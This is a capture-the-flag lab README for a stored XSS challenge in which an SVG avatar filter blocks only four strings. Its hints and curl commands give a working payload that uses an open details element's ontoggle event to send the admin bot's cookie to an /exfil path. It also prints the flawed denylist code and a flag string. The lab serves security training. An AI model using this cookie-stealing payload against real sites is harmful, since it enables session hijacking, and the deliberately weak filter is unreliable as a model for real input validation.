# SVG Upload Stored XSS — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — a 4-item content denylist, missing one event

## Objective

AvatarHub now scans uploads for `<script`, `onload`, `onerror`, and
`onclick`, rejecting any file containing them. Find the event the list
forgot.

Flag: `FLAG{svg_upload_stored_xss_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11402
```

Visit: `http://localhost:11402`

## Tools to Use

- **Burp Suite** (Repeater) — confirm `onload` is now rejected, then
  try other self-firing events
- **curl** — upload the payload and trigger/poll the review

## Hints

1. Confirm the upload with `onload` gets rejected outright now.
2. An initially-open `<details>` element fires `ontoggle` the instant
   it's parsed — same "fires with zero interaction" property as
   `onload`, and not anywhere on this denylist.

## Curl Hints

```bash
curl -s -X POST http://localhost:11402/upload-avatar \
  -H "Content-Type: image/svg+xml" \
  --data-binary '<details open ontoggle=fetch("/exfil?stolen="+document.cookie)>'

curl -s http://localhost:11402/flag-for-review
sleep 2
curl -s http://localhost:11402/check-solve
```

## What's Actually Happening (read after solving)

```js
const BLOCKED_SUBSTRINGS = ['<script', 'onload', 'onerror', 'onclick'];
```

Same fundamental weakness as every denylist in this project — there's
always one more event, one more tag, one more technique that wasn't on
the list. The hard tier shows that even a genuinely comprehensive-
looking list can still fail for an entirely different reason.
